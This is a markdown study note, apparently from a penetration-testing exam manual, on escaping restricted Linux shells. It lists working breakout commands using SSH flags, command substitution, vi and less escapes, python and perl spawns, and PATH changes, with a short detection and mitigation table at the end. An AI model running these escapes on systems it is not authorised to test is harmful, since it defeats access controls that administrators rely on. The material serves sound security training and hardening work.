# Escaping Restricted Shells — Privilege Escalation & Evasion
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** You are dropped into a restricted shell (e.g., `rbash`, `rksh`, `rzsh`) that limits command execution, directory changes, or environment modification.
>
> **FLOW:** ENUMERATE RESTRICTIONS → IDENTIFY AVAILABLE TOOLS → CHOOSE ESCAPE VECTOR → EXECUTE → VERIFY
>
> **PRIMARY CHECKS:** `echo $0` → `env` → `compgen -c` → `echo $PATH`
>
> **GOAL:** Break out of the restricted environment to gain a fully functional, unrestricted shell.

---

## 🎯 OBJECTIVE

Break out of restricted shells that limit user capabilities by exploiting gaps in command limitations, available interpreters, connection methods, or environment variables. Restricted shells are often used to confine users to specific tasks, but misconfigurations or overlooked binaries provide direct paths to a fully functional shell.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Identify current shell and environment
echo $0
echo $SHELL
env
compgen -c  # List all available commands

# Check PATH and writable directories
echo $PATH
ls -ld $(echo $PATH | tr ':' ' ') 2>/dev/null
```

## Manual

### Restriction Testing
```bash
# Test directory changes
cd /tmp
cd /

# Test environment modification
export TEST=value
PATH=/bin:/usr/bin

# Test redirection and execution
> test.txt
bash
sh
```

### Interpreter & Binary Discovery
```bash
# Check for alternative shells
which sh dash zsh csh tcsh 2>/dev/null

# Check for scripting languages
which python python3 perl ruby php awk 2>/dev/null

# Check for editors/pagers
which vi vim nano less more man 2>/dev/null
```

> [!CHECK]  
> **Identify the Restriction Level:**
> - **rbash (Restricted Bourne):** Blocks `cd`, `export`, `>`, and often restricts `$PATH`.
> - **rksh (Restricted Korn):** Blocks shell functions and command execution with `/`.
> - **rzsh (Restricted Z):** Prevents aliases and script execution.
> 
> **Question:** What tools are available that can execute external commands or spawn a new shell?

---

# 🧭 02 — DECISION TREE

```text
                     RESTRICTED SHELL DETECTED
                          │
                          ▼
                 Can you bypass at connection?
                 (e.g., SSH with --noprofile)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              UNRESTRICTED    Test command 
              SHELL GAINED    substitution
                              ($(bash), `bash`)
                                    │
                                   NO
                                    │
                                    ▼
                          Check for editors/pagers
                          (vi, less, man)
                                    │
                                   NO
                                    │
                                    ▼
                          Check for interpreters
                          (python, perl, ruby)
                                    │
                                   NO
                                    │
                                    ▼
                          Test environment/PATH
                          manipulation ($0, SHELL)
                                    │
                                   NO
                                    │
                                    ▼
                          Create script file & execute
                          (if redirection allowed)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — SSH Connection Bypass

> [!WHEN]  
> You are connecting to the restricted shell via SSH and can modify the connection string.

### EXPLOIT

```bash
# Method 1: Force bash without profile restrictions
ssh user@target -t "bash --noprofile"

# Method 2: Specify a different shell directly
ssh user@target -t "/bin/bash"
ssh user@target -t "/bin/sh"

# Method 3: Execute command directly
ssh user@target "bash -i"

# Method 4: Clear environment and bypass rc files
ssh user@target -t "env -i bash --norc --noprofile"
```

---

## Attack Vector 2 — Command Substitution & Variable Expansion

> [!WHEN]  
> The shell allows basic command substitution or variable expansion, but blocks direct execution of `bash`.

### EXPLOIT

```bash
# Via backticks (command substitution)
ls -l `bash`
ls -l `sh`

# Via $() substitution
ls -l $(bash)
ls -l $(sh)

# Via environment variables (often $0 is the current shell)
echo $0
$0

# Exploit SHELL variable (if modification is allowed)
SHELL=/bin/bash
$SHELL
```

---

## Attack Vector 3 — Editor & Pager Escapes

> [!WHEN]  
> Text editors or pagers are available in the restricted environment. These tools have built-in shell escape features.

### EXPLOIT — Vi / Vim

```bash
vi
# Inside vi, type:
:!/bin/bash
# OR
:shell
```

### EXPLOIT — Less / More / Man

```bash
less /etc/passwd
# Inside less, type:
!/bin/bash

man ls
# Inside man, type:
!/bin/bash
```

---

## Attack Vector 4 — Interpreter Spawns

> [!WHEN]  
> A scripting language interpreter is available and not restricted from executing system commands.

### EXPLOIT — Python

```bash
python -c "import os; os.system('/bin/bash')"
python3 -c "import pty; pty.spawn('/bin/bash')"
```

### EXPLOIT — Perl / Ruby / Awk

```bash
perl -e 'exec "/bin/bash";'
ruby -e 'exec "/bin/bash"'
awk 'BEGIN {system("/bin/bash")}'
```

---

## Attack Vector 5 — Environment & PATH Manipulation

> [!WHEN]  
> The restricted shell allows modification of the `PATH` or `SHELL` environment variables, or the current directory (`.`) is in the `PATH`.

### EXPLOIT

```bash
# Reset PATH to standard directories (if blocked)
PATH=/bin:/usr/bin:/sbin:/usr/sbin
export PATH
bash

# If '.' is in PATH, create and execute a script
echo "/bin/bash" > bash
chmod +x bash
./bash
```

---

# 🧪 04 — VERIFICATION

After attempting an escape:

```bash
# Verify shell type
echo $0
echo $SHELL

# Test previously restricted actions
cd /tmp
export TEST=1
echo $TEST
```

> [!SUCCESS]  
> Expected: Commands execute without "restricted" errors, and directory navigation works freely.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove any temporary scripts or files created during the escape attempt.

### Remove Artifacts

```bash
# If you created a local script to bypass restrictions
rm -f ./bash ./escape.sh /tmp/mybash
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
RESTRICTED SHELL ESCAPE
│
├── Connecting via SSH?
│      └── YES → ssh user@host -t "bash --noprofile"
│
├── Command substitution allowed?
│      └── YES → $(bash) or `bash`
│
├── Editors/Pagers available (vi, less, man)?
│      └── YES → :!/bin/bash or !/bin/bash
│
├── Interpreters available (python, perl)?
│      └── YES → python -c "import os; os.system('/bin/bash')"
│
├── Environment variables modifiable?
│      └── YES → SHELL=/bin/bash; $SHELL  OR  PATH=/bin:/usr/bin
│
└── Still stuck?
       └── Check compgen -c for obscure binaries (awk, find, tee)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Identify shell|`echo $0` / `echo $SHELL`|
|List available commands|`compgen -c`|
|SSH bypass|`ssh user@host -t "bash --noprofile"`|
|Command substitution|`ls $(bash)` or `` ls `bash` ``|
|Variable expansion|`$0` or `$SHELL`|
|Vi escape|`:!/bin/bash`|
|Less/Man escape|`!/bin/bash`|
|Python escape|`python3 -c "import pty; pty.spawn('/bin/bash')"`|
|Perl escape|`perl -e 'exec "/bin/bash";'`|
|Reset PATH|`PATH=/bin:/usr/bin; export PATH`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|SSH Bypass|Audit logs showing `-t` or `--noprofile` flags|Use `ForceCommand` in `sshd_config` to restrict execution|
|Interpreter Spawns|Process monitoring showing python/perl spawned by restricted user|Remove unnecessary interpreters from the restricted user's `$PATH`|
|Editor/Pager Escapes|Audit logs showing `vi` or `less` execution|Use restricted versions (e.g., `rvim`) or remove editors entirely|
|PATH Manipulation|Environment variable auditing|Hardcode `$PATH` in the user's profile; mount directories as `noexec`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the shell is restricted."**
> 
> The vulnerability is **the presence of *any* tool, variable, or connection method that retains the ability to execute external processes or modify the environment, creating a gap in the restriction model.**

> [!TLDR]  
> **1. Identify shell (`echo $0`) → 2. List available tools (`compgen -c`) → 3. Test bypass vectors (SSH, substitution, editors, interpreters) → 4. Verify unrestricted access → 5. Clean up artifacts.**

> [!WARNING]  
> **If one method fails, immediately try the next.** Restricted shells are often configured with multiple overlapping restrictions, but administrators frequently forget to remove *all* potential escape vectors (e.g., leaving `awk` or `less` available).

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

